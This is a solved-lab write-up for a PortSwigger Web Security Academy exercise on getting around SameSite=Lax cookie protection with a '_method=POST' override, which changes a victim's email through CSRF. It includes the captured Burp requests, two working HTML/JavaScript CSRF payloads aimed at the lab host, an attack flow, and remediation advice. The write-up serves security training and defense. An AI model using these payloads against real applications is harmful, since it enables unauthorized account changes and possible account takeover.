# Lab: SameSite Lax Bypass via Method Override

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Vulnerability:** Cross-Site Request Forgery (CSRF)  
**Technique:** SameSite Lax Bypass using HTTP Method Override  
**Status:** Solved

## 1. Vulnerability Overview

This lab demonstrates how SameSite=Lax cookie restrictions can be bypassed using HTTP method override functionality.

Browsers generally allow cookies with SameSite=Lax to be included in cross-site top-level navigation requests using GET. However, cross-site POST requests and background requests are normally restricted.

The target application uses a POST endpoint to change the authenticated user's email address. However, it also supports HTTP method override through the `_method` parameter.

By combining a top-level GET navigation with `_method=POST`, an attacker can bypass the browser's Lax restriction while causing the application to process the request as a POST operation.

## 2. Source & Sink Identification

**Source:**
- Attacker-controlled exploit server.
- Victim visits the attacker's page.
- JavaScript uses `document.location` to initiate a top-level navigation.

**Target endpoint:**

```http
POST /my-account/change-email
```

**Sink:**
- Email change functionality.
- The application processes the supplied email parameter and updates the authenticated user's email address.

**Relevant parameter:**

| Parameter | Purpose |
|---|---|
| `email` | Specifies the new email address |
| `_method` | Overrides the HTTP method to POST |

## 3. Vulnerable Request Analysis

After logging in with the provided credentials:

```text
Username: wiener
Password: peter
```

I accessed the account page and captured the email change request using Burp Suite.

**Original request:**

```http
POST /my-account/change-email HTTP/1.1
Host: 0acc0068038012878aeeaac3005200f9.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=[REDACTED]

email=wiener%40gmail.com
```

**Observations:**

- The endpoint uses POST to change the email address.
- The request relies on the authenticated session cookie.
- No CSRF token was present in the captured request.
- The application accepted the email parameter and processed the account update.

## 4. Method Override Investigation

First, I tested whether the endpoint accepted a normal GET request.

The request was converted into GET using Burp Repeater's Change request method functionality.

**Modified request:**

```http
GET /my-account/change-email?email=wiener1%40gmail.com HTTP/1.1
Host: 0acc0068038012878aeeaac3005200f9.web-security-academy.net
Cookie: session=[REDACTED]
```

A normal GET request did not perform the required operation.

Next, I added the method override parameter:

```http
GET /my-account/change-email?email=wiener1%40gmail.com&_method=POST HTTP/1.1
Host: 0acc0068038012878aeeaac3005200f9.web-security-academy.net
Cookie: session=[REDACTED]
```

**Result:**

The application accepted the request and returned:

```http
HTTP/1.1 302 Found
Location: /my-account?id=wiener
```

I manually visited the account page and confirmed that the email address had changed.

This demonstrated that the application supported method overriding through the `_method` parameter.

## 5. Vulnerable Code Analysis

The `_method` parameter is an application/framework-level method override mechanism.

The browser sends an actual GET request:

```http
GET /my-account/change-email?email=test%40gmail.com&_method=POST
```

However, the application interprets `_method=POST` and processes the operation using POST semantics.

This creates an important difference:

- **Browser-level HTTP method:** GET
- **Application-level effective method:** POST

SameSite cookie enforcement considers the actual browser request, which is GET.

The application then processes the overridden method, allowing the state-changing operation to occur.

The underscore in `_method` is not a special HTTP operator. It is part of the parameter name expected by this application's method override functionality.

## 6. Proof of Concept (PoC)

After confirming the method override behavior in Burp Repeater, I created a CSRF proof of concept using the provided PortSwigger Exploit Server.

The attack uses `document.location` to trigger a top-level navigation to the vulnerable endpoint.

### Payload 1

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>
    <script>
        document.location =
            "https://0acc0068038012878aeeaac3005200f9.web-security-academy.net/my-account/change-email?email=csrf-test%40gmail.com&_method=POST";
    </script>
</body>
</html>
```

### Payload 2

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>
    <script>
        document.location =
            "https://0acc0068038012878aeeaac3005200f9.web-security-academy.net/my-account/change-email?email=csrf-1%40gmail.com&_method=POST";
    </script>
</body>
</html>
```

Both payloads use the same exploitation technique. Only the target email address is different.

## 7. Payload Breakdown

**`document.location`**

Initiates a top-level browser navigation to the target URL.

**`email=csrf-test%40gmail.com`**

Specifies the new email address. `%40` is the URL-encoded representation of `@`.

**`_method=POST`**

Instructs the target application's method override mechanism to process the request as POST.

**Complete request behavior:**

```text
Attacker's Exploit Server
          |
          v
Victim visits the malicious page
          |
          v
JavaScript executes document.location
          |
          v
Browser sends top-level GET request
          |
          v
SameSite=Lax cookie may be included
          |
          v
Application processes _method=POST
          |
          v
Email address is changed
```

## 8. Attack Flow

1. Logged into the lab application using `wiener:peter`.
2. Accessed the account page.
3. Captured the email change POST request using Burp Suite.
4. Identified the `/my-account/change-email` endpoint and `email` parameter.
5. Converted the POST request to GET in Burp Repeater.
6. Tested the `_method=POST` parameter.
7. Received a 302 redirect and manually verified that the email address had changed.
8. Created an HTML-based CSRF PoC using `document.location`.
9. Stored the payload on the provided Exploit Server.
10. Used View exploit to test the attack.
11. Used Deliver exploit to victim.
12. The victim's email address was changed and the lab was successfully solved.

## 9. Impact

An attacker can potentially change a victim's email address without their intentional interaction with the target application's email change functionality.

Depending on the application's account recovery and verification mechanisms, changing an account email address may lead to further security consequences.

The demonstrated impact in this lab is an unauthorized email address change.

## 10. Remediation

- Enforce proper CSRF token validation on all state-changing operations.
- Do not allow GET requests to perform state-changing actions.
- Review and restrict HTTP method override functionality.
- Validate the original HTTP method before applying method overrides.
- Use appropriate SameSite cookie settings as an additional defense.
- Validate the Origin and Referer headers where appropriate.
- Require additional verification for sensitive account changes.

## 11. Key Learning Points

- SameSite=Lax does not block every cross-site request.
- Cross-site top-level GET navigation can include Lax cookies.
- The browser's actual HTTP method and the application's effective method can differ.
- `_method=POST` is an application-level method override mechanism, not a universal HTTP feature.
- Method override functionality can introduce CSRF attack opportunities.
- Burp Repeater is useful for investigating endpoint behavior before building a CSRF PoC.
- Exploit Server testing is important for verifying the actual cross-site browser behavior.
- A successful HTTP response alone is not sufficient proof; the actual account state must be verified.

**Final Result:** Successfully solved the PortSwigger Practitioner lab using a SameSite Lax bypass through HTTP method override.
